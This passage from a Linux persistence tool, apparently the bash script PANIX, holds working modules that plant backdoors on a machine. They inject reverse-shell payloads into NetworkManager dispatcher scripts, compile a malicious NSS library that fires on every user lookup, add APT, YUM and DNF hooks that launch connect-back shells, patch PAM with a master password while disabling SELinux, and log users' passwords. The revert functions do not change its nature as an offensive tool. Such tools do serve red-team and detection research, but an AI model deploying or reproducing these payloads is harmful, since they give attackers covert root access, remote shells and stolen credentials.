if [ -n "$VPN_IP4_NUM_ADDRESSES" ] && [ "$VPN_IP4_NUM_ADDRESSES" -gt 0 ]; then
	ADDRESS_FAMILIES="$ADDRESS_FAMILIES inet"
fi
if [ -n "$VPN_IP6_NUM_ADDRESSES" ] && [ "$VPN_IP6_NUM_ADDRESSES" -gt 0 ]; then
	ADDRESS_FAMILIES="$ADDRESS_FAMILIES inet6"
fi

# We're probably bringing the interface down.
[ -n "$ADDRESS_FAMILIES" ] || ADDRESS_FAMILIES="inet"

# Fake ifupdown environment
export IFACE="$1"
export LOGICAL="$1"
export METHOD="NetworkManager"
export VERBOSITY="0"

for i in $ADDRESS_FAMILIES; do
	export ADDRFAM="$i"

	# Run the right scripts
	case "$2" in
		up|vpn-up)
			export MODE="start"
			export PHASE="post-up"
			run-parts /etc/network/if-up.d
			;;
		down|vpn-down)
			export MODE="stop"
			export PHASE="post-down"
			run-parts /etc/network/if-post-down.d
			;;
		hostname|dhcp4-change|dhcp6-change)
			# Do nothing
			;;
		*)
			echo "$0: called with unknown action \`$2'" 1>&2
			exit 1
			;;
	esac
done

# Insert payload here:
__PAYLOAD_PLACEHOLDER__
EOF

		chmod +x "$dispatcher_file"
		echo "[+] Created new dispatcher file: $dispatcher_file"
	fi

	# Replace the placeholder with the actual payload if present.
	if grep -q "__PAYLOAD_PLACEHOLDER__" "$dispatcher_file"; then
		# Escape the payload for use in sed
		local escaped_payload
		escaped_payload=$(printf '%s\n' "$payload" | sed 's/[\/&]/\\&/g')
		sed -i "s/__PAYLOAD_PLACEHOLDER__/$escaped_payload/" "$dispatcher_file"
		echo "[+] Replaced payload placeholder with actual payload."
	else
		# If the file already exists and no placeholder is found,
		# check if the payload is already present.
		if grep -qF "$payload" "$dispatcher_file"; then
			echo "[+] Payload already exists in $dispatcher_file."
		else
			echo "[+] Adding payload to $dispatcher_file..."
			echo "$payload" >> "$dispatcher_file"
			chmod +x "$dispatcher_file"
			echo "[+] Payload added successfully."
		fi
	fi

	echo "[+] Using dispatcher file: $dispatcher_file"
}

# Revert Module: revert_network_manager.sh
revert_network_manager() {
	usage_revert_network_manager() {
		echo "Usage: ./panix.sh --revert network-manager"
		echo "Reverts any changes made by the setup_network-manager module."
	}
	if ! check_root; then
		echo "Error: This function can only be run as root."
		return 1
	fi

	local dispatcher_file="/etc/NetworkManager/dispatcher.d/01-ifupdown"
	local custom_file="/etc/NetworkManager/dispatcher.d/panix-dispatcher.sh"

	# Function to remove payload from dispatcher file
	remove_payload() {
		local file="$1"
		if [[ -f "$file" ]]; then
			echo "[+] Checking for payload in $file..."

			if ! grep -q "bash -i >& " "$file" && ! grep -q "nohup setsid bash -c" "$file"; then
				echo "[+] No payload found in $file."
			else
				echo "[!] Payload found in $file. Removing..."
				sed -i '/bash -i >& /d' "$file"
				sed -i '/nohup setsid bash -c/d' "$file"
				echo "[+] Payload removed from $file."
			fi
		else
			echo "[-] File not found: $file"
		fi
	}

	# Remove payload from dispatcher files
	if [[ -f "$dispatcher_file" ]]; then
		remove_payload "$dispatcher_file"
	fi

	if [[ -f "$custom_file" ]]; then
		echo "[+] Removing custom dispatcher file: $custom_file..."
		rm -f "$custom_file"
		echo "[+] Custom dispatcher file removed."
	fi

	echo "[+] NetworkManager persistence reverted."
	return 0
}

# Module: setup_nss.sh
setup_nss() {
	local default=0
	local custom=0
	local ip=""
	local port=""
	local payload=""
	local module_name="panix"

	# NSS (Name Service Switch) module persistence.
	#
	# NSS modules are shared libraries loaded via dlopen() into any
	# process that resolves users, groups, or hosts — including
	# privileged processes like sudo, su, login, sshd, id, ssh, cron,
	# systemd, etc.
	#
	# This technique compiles a malicious NSS shared library that hooks
	# into passwd lookups (_nss_<name>_getpwnam_r). The module fires
	# the payload on every user lookup and returns NSS_STATUS_NOTFOUND
	# so the lookup chain continues to the real "files" module — making
	# it transparent.
	#
	# The module is registered by appending its name to the "passwd:"
	# line in /etc/nsswitch.conf.
	#
	# Root only: requires writing to the system library path and
	# modifying /etc/nsswitch.conf.
	#
	# Triggers: sudo, su, login, sshd, id, ssh, cron — anything that
	# calls getpwnam(), getpwuid(), or related NSS functions.
	#
	# Ref: man nsswitch.conf, man nss

	usage_nss() {
		echo "Usage: ./panix.sh --nss [OPTIONS]"
		echo "--examples                         Display command examples"
		echo "--default                          Use default reverse shell payload"
		echo "  --ip <ip>                          Specify IP address"
		echo "  --port <port>                      Specify port number"
		echo "--custom                           Use custom payload"
		echo "  --payload <payload>                Specify custom payload command"
		echo "--help|-h                          Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--default )
				default=1
				;;
			--custom )
				custom=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--payload )
				shift
				payload="$1"
				;;
			--examples )
				echo "Examples:"
				echo "--default:"
				echo "sudo ./panix.sh --nss --default --ip 10.10.10.10 --port 1337"
				echo ""
				echo "--custom:"
				echo "sudo ./panix.sh --nss --custom --payload 'echo PWNED >> /tmp/nss-hit'"
				exit 0
				;;
			--help|-h )
				usage_nss
				exit 0
				;;
			* )
				echo "Invalid option for --nss: $1"
				echo "Try './panix.sh --nss --help' for more information."
				exit 1
				;;
		esac
		shift
	done

	# Root check
	if ! check_root; then
		echo "Error: This technique requires root privileges."
		echo "NSS modules must be installed in the system library path."
		exit 1
	fi

	# Check gcc is available
	local compiler=""
	for cc in gcc cc; do
		if command -v "$cc" &>/dev/null; then
			compiler="$cc"
			break
		fi
	done

	if [[ -z "$compiler" ]]; then
		echo "Error: No C compiler found (gcc, cc)."
		echo "Install with: apt install gcc (Debian/Ubuntu) or yum install gcc (RHEL/CentOS)"
		exit 1
	fi

	# Validate arguments
	if [[ $default -eq 1 && $custom -eq 1 ]]; then
		echo "Error: --default and --custom cannot be specified together."
		echo "Try './panix.sh --nss --help' for more information."
		exit 1
	fi

	if [[ $default -eq 0 && $custom -eq 0 ]]; then
		echo "Error: Either --default or --custom must be specified."
		echo "Try './panix.sh --nss --help' for more information."
		exit 1
	fi

	if [[ $default -eq 1 ]]; then
		if [[ -z $ip || -z $port ]]; then
			echo "Error: --ip and --port must be specified when using --default."
			echo "Try './panix.sh --nss --help' for more information."
			exit 1
		fi
		payload="nohup setsid bash -c 'bash -i >& /dev/tcp/${ip}/${port} 0>&1' > /dev/null 2>&1 &"
	fi

	if [[ $custom -eq 1 && -z "$payload" ]]; then
		echo "Error: --payload must be specified when using --custom."
		echo "Try './panix.sh --nss --help' for more information."
		exit 1
	fi

	# ================================================================
	# Step 1: Detect the system library path
	# ================================================================
	# NSS modules must live in the same directory as libnss_files.so.2

	local lib_dir=""
	for candidate in /lib/x86_64-linux-gnu /lib/aarch64-linux-gnu /lib64 /usr/lib64 /usr/lib /lib; do
		if [[ -f "${candidate}/libnss_files.so.2" ]]; then
			lib_dir="$candidate"
			break
		fi
	done

	if [[ -z "$lib_dir" ]]; then
		echo "[-] Error: Could not locate libnss_files.so.2 on this system."
		echo "    Cannot determine the correct library path for NSS modules."
		exit 1
	fi

	echo "[*] System NSS library path: $lib_dir"

	local so_path="${lib_dir}/libnss_${module_name}.so.2"
	local c_source="/tmp/.panix_nss.c"

	# ================================================================
	# Step 2: Compile the NSS module
	# ================================================================
	# The module implements _nss_<name>_getpwnam_r which is called on
	# every passwd lookup (id, sudo, su, login, sshd, etc.).
	#
	# Key design:
	# - Fork + exec the payload in a child process (non-blocking)
	# - Use a lock file with a short TTL to avoid firing on every
	#   single NSS call (rate-limit to once per 60 seconds)
	# - Return NSS_STATUS_NOTFOUND so the lookup chain continues
	#   to "files" (transparent to the caller)

	local encoded_payload
	encoded_payload=$(printf '%s' "$payload" | base64 -w0)

	cat > "$c_source" <<- 'CEOF'
	// PANIX NSS persistence module
	// Ref: man nsswitch.conf, man nss
	#define _GNU_SOURCE
	#include <stdlib.h>
	#include <unistd.h>
	#include <sys/types.h>
	#include <string.h>
	#include <errno.h>
	#include <pwd.h>

	// NSS status values — defined manually to avoid requiring nss.h
	// (nss.h may not be present without libc6-dev on minimal installs)
	enum nss_status {
	    NSS_STATUS_TRYAGAIN = -2,
	    NSS_STATUS_UNAVAIL  = -1,
	    NSS_STATUS_NOTFOUND =  0,
	    NSS_STATUS_SUCCESS  =  1,
	    NSS_STATUS_RETURN   =  2
	};

	#define GUARD_ENV "PANIX_NSS_GUARD"

	static int should_fire(void) {
	    // Re-entry guard: prevents recursive firing when the child
	    // process (bash/system) triggers NSS lookups itself.
	    // Each new process invocation starts with a clean environment,
	    // so this only blocks recursion within the same call chain.
	    if (getenv(GUARD_ENV) != NULL) return 0;
	    return 1;
	}

	// Common payload execution logic used by all hooks
	static void fire_payload(void) {
	    // Set re-entry guard BEFORE forking — the child inherits it,
	    // preventing infinite recursion when bash triggers NSS lookups.
	    setenv(GUARD_ENV, "1", 1);

	    pid_t pid = fork();
	    if (pid == 0) {
	        // Child: detach and run payload
	        setsid();
	        // Close inherited fds to avoid blocking the caller
	        for (int fd = 0; fd < 1024; fd++) close(fd);
	        system("echo PANIX_B64_PAYLOAD | base64 -d | bash");
	        _exit(0);
	    }

	    // Parent: unset guard so future process invocations can fire
	    unsetenv(GUARD_ENV);
	}

	// Hook: getpwnam_r — triggered by name-based lookups (id root, sudo, etc.)
	enum nss_status _nss_panix_getpwnam_r(
	    const char *name,
	    struct passwd *result,
	    char *buffer,
	    size_t buflen,
	    int *errnop
	) {
	    if (should_fire()) fire_payload();
	    *errnop = ENOENT;
	    return NSS_STATUS_NOTFOUND;
	}

	// Hook: getpwuid_r — triggered by UID-based lookups (id, whoami, etc.)
	enum nss_status _nss_panix_getpwuid_r(
	    uid_t uid,
	    struct passwd *result,
	    char *buffer,
	    size_t buflen,
	    int *errnop
	) {
	    if (should_fire()) fire_payload();
	    *errnop = ENOENT;
	    return NSS_STATUS_NOTFOUND;
	}
	CEOF

	# Replace placeholder with actual base64-encoded payload
	sed -i "s|PANIX_B64_PAYLOAD|${encoded_payload}|" "$c_source"

	echo "[*] Compiling NSS module..."
	"$compiler" -shared -fPIC -o "$so_path" "$c_source" 2>/dev/null
	if [[ $? -ne 0 ]]; then
		echo "[-] Error: Failed to compile NSS module."
		rm -f "$c_source"
		exit 1
	fi

	chmod 0644 "$so_path"
	rm -f "$c_source"
	echo "[+] Installed NSS module: $so_path"

	# ================================================================
	# Step 3: Register the module in /etc/nsswitch.conf
	# ================================================================
	# Append our module name to the "passwd:" line so it gets loaded
	# on every user lookup. We add it BEFORE "files" so our hook fires
	# first, then falls through to normal resolution.

	local nsswitch="/etc/nsswitch.conf"

	if [[ ! -f "$nsswitch" ]]; then
		echo "[-] Error: $nsswitch not found."
		rm -f "$so_path"
		exit 1
	fi

	# Backup nsswitch.conf
	if ! grep -q "# PANIX" "$nsswitch" 2>/dev/null; then
		cp "$nsswitch" "${nsswitch}.panix.bak"
		echo "[*] Backed up $nsswitch to ${nsswitch}.panix.bak"
	fi

	# Check if our module is already registered
	if grep -qP "^passwd:.*\b${module_name}\b" "$nsswitch" 2>/dev/null; then
		echo "[*] NSS module '$module_name' is already registered in $nsswitch."
	else
		# Insert our module name right after "passwd:" and before existing entries
		sed -i "s/^passwd:\(.*\)/passwd: ${module_name}\1 # PANIX/" "$nsswitch"
		echo "[+] Registered '$module_name' in $nsswitch"
	fi

	echo "[*] Current passwd line:"
	echo "    $(grep '^passwd:' "$nsswitch")"

	# ================================================================
	# Step 4: Validate
	# ================================================================

	echo ""
	echo "[*] Validating NSS module loads correctly..."
	# Set the re-entry guard so the validation doesn't trigger the payload
	if PANIX_NSS_GUARD=1 id root &>/dev/null; then
		echo "[+] NSS validation passed (id root succeeded)."
	else
		echo "[!] WARNING: 'id root' failed after module installation!"
		echo "[!] Rolling back to prevent system breakage..."
		if [[ -f "${nsswitch}.panix.bak" ]]; then
			mv "${nsswitch}.panix.bak" "$nsswitch"
			echo "[+] Restored nsswitch.conf from backup."
		fi
		rm -f "$so_path"
		echo "[+] Removed NSS module."
		exit 1
	fi

	# ================================================================
	# Summary
	# ================================================================

	echo ""
	echo "[+] NSS module persistence established!"
	echo "[*] Module:  $so_path"
	echo "[*] Config:  $nsswitch"
	echo "[*] Payload fires on every user/group lookup (once per process invocation)."
	echo "[*] Triggers: sudo, su, login, sshd, id, ssh, cron — any process"
	echo "    that calls getpwnam() or related NSS functions."
	echo "[*] To test: id root (or just: id)"
}

# Revert Module: revert_nss.sh
revert_nss() {
	usage_revert_nss() {
		echo "Usage: ./panix.sh --revert nss"
		echo "Reverts any changes made by the setup_nss module."
	}

	if ! check_root; then
		echo "Error: This function can only be run as root."
		return 1
	fi

	local found=0
	local module_name="panix"
	local nsswitch="/etc/nsswitch.conf"

	# ================================================================
	# Step 1: Remove PANIX module from nsswitch.conf
	# ================================================================

	if [[ -f "$nsswitch" ]]; then
		if [[ -f "${nsswitch}.panix.bak" ]]; then
			mv "${nsswitch}.panix.bak" "$nsswitch"
			echo "[+] Restored nsswitch.conf from backup."
			found=1
		elif grep -qP "\b${module_name}\b" "$nsswitch" 2>/dev/null; then
			# Remove the module name and the PANIX marker
			sed -i "s/ ${module_name}//g; s/ # PANIX//g" "$nsswitch"
			echo "[+] Removed '${module_name}' from $nsswitch"
			found=1
		fi
	fi

	# ================================================================
	# Step 2: Remove the NSS shared library
	# ================================================================

	for lib_dir in /lib/x86_64-linux-gnu /lib/aarch64-linux-gnu /lib64 /usr/lib64 /usr/lib /lib; do
		local so_path="${lib_dir}/libnss_${module_name}.so.2"
		if [[ -f "$so_path" ]]; then
			rm -f "$so_path"
			echo "[+] Removed NSS module: $so_path"
			found=1
		fi
	done

	# ================================================================
	# Summary
	# ================================================================

	if [[ $found -eq 0 ]]; then
		echo "[-] No PANIX NSS persistence artifacts found."
	else
		echo "[+] NSS persistence reverted."
		echo "[*] Verify with: grep '^passwd:' /etc/nsswitch.conf"
	fi

	return 0
}

# Module: setup_package_manager_persistence.sh
setup_package_manager_persistence() {
	local ip=""
	local port=""
	local mechanism=""

	if ! check_root; then
		echo "Error: This function can only be run as root."
		exit 1
	fi

	usage_package_manager_persistence() {
		echo "Usage: ./panix.sh --package-manager [OPTIONS]"
		echo "--examples                   Display command examples"
		echo "--ip <ip>                    Specify IP address"
		echo "--port <port>                Specify port number"
		echo "--apt | --yum | --dnf        Use APT, YUM or DNF package manager"
		echo "--help|-h                    Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--apt | --dnf | --yum )
				mechanism="$1"
				;;
			--examples )
				echo "Example:"
				echo "sudo ./panix.sh --package-manager --ip 10.10.10.10 --port 1337 --apt | --yum | --dnf"
				exit 0
				;;
			--help|-h)
				usage_package_manager_persistence
				exit 0
				;;
			* )
				echo "Invalid option: $1"
				echo "Try './panix.sh --package-manager --help' for more information."
				exit 1
		esac
		shift
	done

	if [[ -z $ip || -z $port || -z $mechanism ]]; then
		echo "Error: --ip, --port, and one of --apt, --yum, or --dnf must be specified."
		echo "Try './panix.sh --package-manager --help' for more information."
		exit 1
	fi
	# If anyone finds a way for EOF to work with indentation in both an editor and on the host, LMK lol.
	local python_script=$(echo -e "#!/usr/bin/env python\nHOST = \"$ip\"\nPORT = $port\n\ndef connect(host_port):\n\timport socket\n\ts = socket.socket(socket.AF_INET, socket.SOCK_STREAM)\n\ts.connect(host_port)\n\treturn s\n\ndef wait_for_command(s):\n\timport subprocess\n\tdata = s.recv(1024)\n\tif data == \"quit\":\n\n\t\ts.close()\n\t\tsys.exit(0)\n\telif len(data) == 0:\n\t\treturn True\n\telse:\n\t\tproc = subprocess.Popen(data, shell=True,\n\t\tstdout=subprocess.PIPE, stderr=subprocess.PIPE,\n\t\tstdin=subprocess.PIPE)\n\t\tstdout_value = proc.stdout.read() + proc.stderr.read()\n\t\ts.send(stdout_value)\n\t\treturn False\n\ndef main():\n\timport sys, os, socket, time\n\twhile True:\n\t\tsocket_died = False\n\t\ttry:\n\t\t\ts = connect((HOST, PORT))\n\t\t\twhile not socket_died:\n\t\t\t\tsocket_died = wait_for_command(s)\n\t\t\ts.close()\n\t\texcept socket.error:\n\t\t\tpass\n\t\ttime.sleep(5)\n\nif __name__ == \"__main__\":\n\tmain()")

	case $mechanism in
		--apt )
			if [[ ! -x "$(command -v apt)" ]]; then
				echo "APT is not installed. Please install APT to use this option."
				echo "Try './panix.sh --package-manager --help' for more information."
				exit 1
			fi

			path="/etc/apt/apt.conf.d/01python-upgrades"
			echo -e "APT::Update::Pre-Invoke {\"(nohup setsid /bin/bash -c 'bash -i >& /dev/tcp/$ip/$port 0>&1' > /dev/null 2>&1 &) &\"};" > $path
			echo "[+] APT persistence established"
			;;

		--yum )
			if [[ ! -x "$(command -v yum)" ]]; then
				echo "Yum is not installed. Please install Yum to use this option."
				echo "Try './panix.sh --package-manager --help' for more information."
				exit 1
			fi

			if [[ -x "$(command -v dnf)" && "$(readlink -f "$(which yum)")" == "$(which dnf)" ]]; then
				echo "Yum is symlinked to DNF. Please use --dnf option."
				echo "Try './panix.sh --package-manager --help' for more information."
				exit 1
			fi

			echo "$python_script" > /usr/lib/yumcon
			chmod +x /usr/lib/yumcon

			echo -e "[main]\nenabled=1" > /etc/yum/pluginconf.d/yumcon.conf
			
			# If anyone finds a way for EOF to work with indentation in both an editor and on the host, LMK lol.
			echo -e "import os\n\ntry:\n\tfrom yum.plugins import TYPE_INTERACTIVE, PluginYumExit\n\trequires_api_version = '2.0'\n\tplugin_type = TYPE_INTERACTIVE\nexcept ImportError:\n\trequires_api_version = '1.0'\n\ndef pretrans_hook(conduit):\n\tos.system('setsid /usr/lib/yumcon 2>/dev/null & ')" > /usr/lib/yum-plugins/yumcon.py

			echo "[+] Yum persistence established"
			;;

		--dnf )
			if [[ ! -x "$(command -v dnf)" ]]; then
				echo "DNF is not installed. Please install DNF to use this option."
				echo "Try './panix.sh --package-manager --help' for more information."
				exit 1
			fi

			python_version=$(ls /usr/lib | grep -oP 'python3\.\d+' | head -n 1)
			python_path=$(which python)

			echo "$python_script" > /usr/lib/$python_version/site-packages/dnfcon
			chmod +x /usr/lib/$python_version/site-packages/dnfcon

			# If anyone finds a way for EOF to work with indentation in both an editor and on the host, LMK lol.
			echo -e "import dnf\nimport os\n\ndef execute_dnfcon():\n\tos.system('setsid /usr/lib/$python_version/site-packages/dnfcon 2>/dev/null &')\n\nclass BackdoorPlugin(dnf.Plugin):\n\tname = 'dnfcon'\n\n\tdef __init__(self, base, cli):\n\t\tsuper(BackdoorPlugin, self).__init__(base, cli)\n\t\texecute_dnfcon()\n\n\tdef __init__(self, base, conf, **kwargs):\n\t\tdnf.Plugin.__init__(self, base, conf, **kwargs)\n\t\texecute_dnfcon()\n\nplugin = BackdoorPlugin" > /usr/lib/$python_version/site-packages/dnf-plugins/dnfcon.py
			chmod +x /usr/lib/$python_version/site-packages/dnf-plugins/dnfcon.py
			
			echo -e "[main]\nenabled=1" > /etc/dnf/plugins/dnfcon.conf

			echo "[+] DNF persistence established"
			;;
	esac
	echo "[+] Package manager persistence established!"
}

# Revert Module: revert_package_manager_persistence.sh
revert_package_manager() {
	usage_revert_package_manager() {
		echo "Usage: ./panix.sh --revert package-manager"
		echo "Reverts any changes made by the setup_package_manager_persistence module."
	}

	if ! check_root; then
		echo "Error: This function can only be run as root."
		return 1
	fi

	# Revert APT persistence
	if [[ -f "/etc/apt/apt.conf.d/01python-upgrades" ]]; then
		echo "[+] Removing malicious APT configuration..."
		rm -f "/etc/apt/apt.conf.d/01python-upgrades"
		echo "[+] Malicious APT configuration removed."
	else
		echo "[-] Malicious APT configuration not found."
	fi

	# Revert YUM persistence
	if [[ -f "/usr/lib/yumcon" ]] || [[ -f "/usr/lib/yum-plugins/yumcon.py" ]] || [[ -f "/etc/yum/pluginconf.d/yumcon.conf" ]]; then
		echo "[+] Removing malicious YUM configurations and scripts..."

		# Remove the malicious script
		if [[ -f "/usr/lib/yumcon" ]]; then
			rm -f "/usr/lib/yumcon"
			echo "[+] Removed /usr/lib/yumcon."
		fi

		# Remove the YUM plugin
		if [[ -f "/usr/lib/yum-plugins/yumcon.py" ]]; then
			rm -f "/usr/lib/yum-plugins/yumcon.py"
			echo "[+] Removed /usr/lib/yum-plugins/yumcon.py."
		fi

		# Remove the plugin configuration
		if [[ -f "/etc/yum/pluginconf.d/yumcon.conf" ]]; then
			rm -f "/etc/yum/pluginconf.d/yumcon.conf"
			echo "[+] Removed /etc/yum/pluginconf.d/yumcon.conf."
		fi

		echo "[+] Malicious YUM configurations and scripts removed."
	else
		echo "[-] Malicious YUM configurations and scripts not found."
	fi

	# Revert DNF persistence
	python_version=$(ls /usr/lib | grep -oP 'python3\.\d+' | head -n 1)
	if [[ -f "/usr/lib/${python_version}/site-packages/dnfcon" ]] || [[ -f "/usr/lib/${python_version}/site-packages/dnf-plugins/dnfcon.py" ]] || [[ -f "/etc/dnf/plugins/dnfcon.conf" ]]; then
		echo "[+] Removing malicious DNF configurations and scripts..."

		# Remove the malicious script
		if [[ -f "/usr/lib/${python_version}/site-packages/dnfcon" ]]; then
			rm -f "/usr/lib/${python_version}/site-packages/dnfcon"
			echo "[+] Removed /usr/lib/${python_version}/site-packages/dnfcon."
		fi

		# Remove the DNF plugin
		if [[ -f "/usr/lib/${python_version}/site-packages/dnf-plugins/dnfcon.py" ]]; then
			rm -f "/usr/lib/${python_version}/site-packages/dnf-plugins/dnfcon.py"
			echo "[+] Removed /usr/lib/${python_version}/site-packages/dnf-plugins/dnfcon.py."
		fi

		# Remove the plugin configuration
		if [[ -f "/etc/dnf/plugins/dnfcon.conf" ]]; then
			rm -f "/etc/dnf/plugins/dnfcon.conf"
			echo "[+] Removed /etc/dnf/plugins/dnfcon.conf."
		fi

		echo "[+] Malicious DNF configurations and scripts removed."
	else
		echo "[-] Malicious DNF configurations and scripts not found."
	fi

	return 0
}

# Module: setup_pam.sh
setup_pam_persistence() {
	local pam_version=""
	local password=""
	local mechanism=""
	local log=""
	local backdoor=""
	local ip=""
	local port=""
	local path=""

	if [[ $EUID -ne 0 ]]; then
		echo "[-] This function can only be run as root."
		exit 1
	fi

	usage_pam_persistence() {
		echo "Usage: ./panix.sh --pam [OPTIONS]"
		echo "--examples                   Display command examples"
		echo "--module                     Inject rogue PAM module"
		echo "  --password <password>        Specify the backdoor password"
		echo "--pam-exec                   Inject via PAM_EXEC"
		echo "  --log                        Log user passwords"
		echo "  --backdoor                   Inject reverse shell backdoor"
		echo "    --ip <ip>                    Specify IP address"
		echo "    --port <port>                Specify port number"
		echo "--help|-h                    Show this help message"
	}

	while [[ "$1" != "" ]]; do
		case $1 in
			--password )
				shift
				password="$1"
				;;
			--module | --pam-exec )
				mechanism="$1"
				;;
			--log )
				log=1
				;;
			--backdoor )
				backdoor=1
				;;
			--ip )
				shift
				ip="$1"
				;;
			--port )
				shift
				port="$1"
				;;
			--examples )
				echo "Example:"
				echo "sudo ./panix.sh --pam --module --password <password>"
				echo "sudo ./panix.sh --pam --pam-exec --log"
				echo "sudo ./panix.sh --pam --pam-exec --backdoor --ip 10.10.10.10 --port 1337"
				exit 0
				;;
			--help|-h)
				usage_pam_persistence
				exit 0
				;;
			* )
				echo "[-] Invalid option: $1"
				echo "Try './panix.sh --pam --help' for more information."
				exit 1
		esac
		shift
	done

	if [[ -z $mechanism ]]; then
		echo "[-] Missing required option: --module or --pam-exec."
		echo "Try './panix.sh --pam --help' for more information."
		exit 1
	fi

	if [[ "$mechanism" == "--module" && -z $password ]]; then
		echo "[-] --module requires --password."
		echo "Try './panix.sh --pam --help' for more information."
		exit 1
	fi

	if [[ "$mechanism" == "--pam-exec" ]]; then
		if [[ -z $log && -z $backdoor ]]; then
			echo "[-] --pam-exec requires either --log or --backdoor."
			echo "Try './panix.sh --pam --help' for more information."
			exit 1
		fi
		if [[ $backdoor -eq 1 && ( -z $ip || -z $port ) ]]; then
			echo "[-] --backdoor requires --ip and --port."
			echo "Try './panix.sh --pam --help' for more information."
			exit 1
		fi
	fi

	case $mechanism in
		# Inspired by: https://github.com/zephrax/linux-pam-backdoor
		--module )
			echo "[!] This module is tricky.. It may not work on all systems."
			echo "[!] Tested on: Debian 11, CentOS Stream 9 & RHEL 9.4"
			echo "[!] For older versions of PAM, the source may not be available anymore."
			echo "[+] Determining PAM version..."
			if [ -f /etc/os-release ]; then
				. /etc/os-release
				linux_distro=${ID_LIKE:-$ID}
			else
				linux_distro=$(uname -s | tr '[:upper:]' '[:lower:]')
			fi

			case "$linux_distro" in
				*ubuntu*|*debian*|*mint*|*kali*)
					pam_version=$(dpkg -s libpam-modules 2>/dev/null | grep -i '^Version:' | awk '{ print $2 }')
					if [ -n "$pam_version" ]; then
						pam_version="${pam_version%%-*}"
					else
						echo "[-] PAM version not found on this system."
						exit 1
					fi
					;;
				*rhel*|*centos*|*fedora*)
					if command -v rpm &>/dev/null; then
						pam_version=$(rpm -q pam --queryformat '%{VERSION}-%{RELEASE}\n' 2>/dev/null)
						if [ -n "$pam_version" ]; then
							pam_version="${pam_version%%-*}"
						else
							echo "[-] PAM package not found."
							exit 1
						fi
					else
						echo "[-] RPM package manager not found."
						exit 1
					fi
					;;
				*)
					echo "[-] Unsupported distribution: $linux_distro"
					exit 1
					;;
			esac

			echo "[+] Detected PAM Version: '${pam_version}'"

			local dl_url="https://github.com/linux-pam/linux-pam/releases/download/v${pam_version}/Linux-PAM-${pam_version}.tar.xz"
			local src_dir="/tmp/Linux-PAM-${pam_version}"
			local tar_file="/tmp/linux_pam.tar"

			echo "[+] Downloading PAM source..."
			if command -v curl &>/dev/null; then
				curl -fsSL -o "$tar_file" "$dl_url"
			elif command -v wget &>/dev/null; then
				wget -q -O "$tar_file" "$dl_url"
			else
				echo "[-] Neither curl nor wget is available. Please install one of them and try again."
				exit 1
			fi

			if [ -f "$tar_file" ]; then
				echo "[+] Download completed. Extracting..."
				if tar -xvf "$tar_file" -C /tmp/ > /dev/null 2>&1; then
					rm -f "$tar_file"
					if [ -d "$src_dir" ]; then
						echo "[+] Extraction completed."
					else
						echo "[-] Extraction failed: Source directory not found."
						exit 1
					fi
				else
					echo "[-] Extraction failed."
					exit 1
				fi
			else
				echo "[-] Download failed: TAR file not found."
				echo "[-] Please check the PAM version and download the source manually (if still available) from: $dl_url"
				exit 1
			fi

			echo "[+] Modifying PAM source..."
			local target_file="$src_dir/modules/pam_unix/pam_unix_auth.c"
			if grep -q "retval = _unix_verify_password(pamh, name, p, ctrl);" "$target_file"; then
				sed -i '/retval = _unix_verify_password(pamh, name, p, ctrl);/a\
				if (p != NULL && strcmp(p, "'$password'") != 0) { retval = _unix_verify_password(pamh, name, p, ctrl); } else { retval = PAM_SUCCESS; }' "$target_file"
				echo "[+] Source modified successfully."
			else
				echo "[-] Target string not found in $target_file. Modification failed."
				exit 1
			fi

			echo "[+] Compiling PAM source..."
			cd "$src_dir" || exit
			if [ ! -f "./configure" ]; then
				./autogen.sh
				if [ $? -ne 0 ]; then
					echo "[-] autogen.sh failed."
					exit 1
				fi
			fi
			./configure > /dev/null 2>&1
			if [ $? -ne 0 ]; then
				echo "[-] Configuration failed."
				exit 1
			fi
			make -j"$(nproc)" > /dev/null 2>&1
			if [ $? -ne 0 ]; then
				echo "[-] Compilation failed during make."
				exit 1
			fi

			if [ ! -f "modules/pam_unix/.libs/pam_unix.so" ]; then
				echo "[-] Compilation failed: PAM library not created."
				exit 1
			fi

			echo "[+] PAM compiled successfully."

			echo "[+] Detecting PAM library directory..."
			local dest_dir=""
			local possible_dirs=(
				"/lib/security"
				"/lib64/security"
				"/lib/x86_64-linux-gnu/security"
				"/usr/lib/security"
				"/usr/lib64/security"
				"/usr/lib/x86_64-linux-gnu/security"
			)

			for dir in "${possible_dirs[@]}"; do
				if [ -d "$dir" ] && [ -f "$dir/pam_unix.so" ]; then
					dest_dir="$dir"
					break
				fi
			done

			if [ -z "$dest_dir" ]; then
				echo "[-] Could not detect a valid PAM library directory."
				exit 1
			fi

			echo "[+] Backing up original PAM library..."
			mv -f "$dest_dir/pam_unix.so" "$dest_dir/pam_unix.so.bak"

			echo "[+] Copying PAM library to $dest_dir..."
			mv -f modules/pam_unix/.libs/pam_unix.so "$dest_dir"

			echo "[+] Checking SELinux status..."
			if command -v sestatus &>/dev/null && sestatus | grep -q "enabled"; then
				echo "[!] SELinux is enabled. Disabling SELinux..."
				setenforce 0
				echo "[!] SELinux disabled. Re-enable it after testing if necessary."
			fi

			echo "[+] Rogue PAM injected!"
			echo ""
			echo "You can now login to any user (including root) with a login shell using your specified password."
			echo "Example: su - user"
			echo "Example: ssh user@ip"
			;;

		--pam-exec )

			# Technique used from: https://embracethered.com/blog/posts/2022/post-exploit-pam-ssh-password-grabbing/
			if [[ $log -eq 1 ]]; then

				if [[ -f /etc/os-release ]]; then
					# Source the os-release file to get OS details
					. /etc/os-release
					os_id=${ID_LIKE:-$ID}  # Use ID_LIKE if available, otherwise use ID

					if [[ "$os_id" == *"debian"* ]]; then
						path="/etc/pam.d/common-auth"
						echo "[+] Detected Debian/Ubuntu-based system. Path set to: $path"
					elif [[ "$os_id" == *"rhel"* || "$os_id" == *"fedora"* || "$os_id" == *"centos"* ]]; then
						path="/etc/pam.d/sshd"
						echo "[+] Detected Red Hat/CentOS/Fedora-based system. Path set to: $path"
					else
						echo "[-] Unsupported OS detected: $os_id"
						exit 1
					fi
				else
					echo "[-] Error: Unable to detect the operating system. /etc/os-release not found."
					exit 1
				fi

				# Step 1: Create the script /var/log/spy.sh
				echo "[+] Creating /var/log/spy.sh..."

				echo -e "#!/bin/sh\necho \"    \$(date) \$PAM_USER, \$(cat -), From: \$PAM_RHOST\" >> /var/log/panix.log" > /var/log/spy.sh

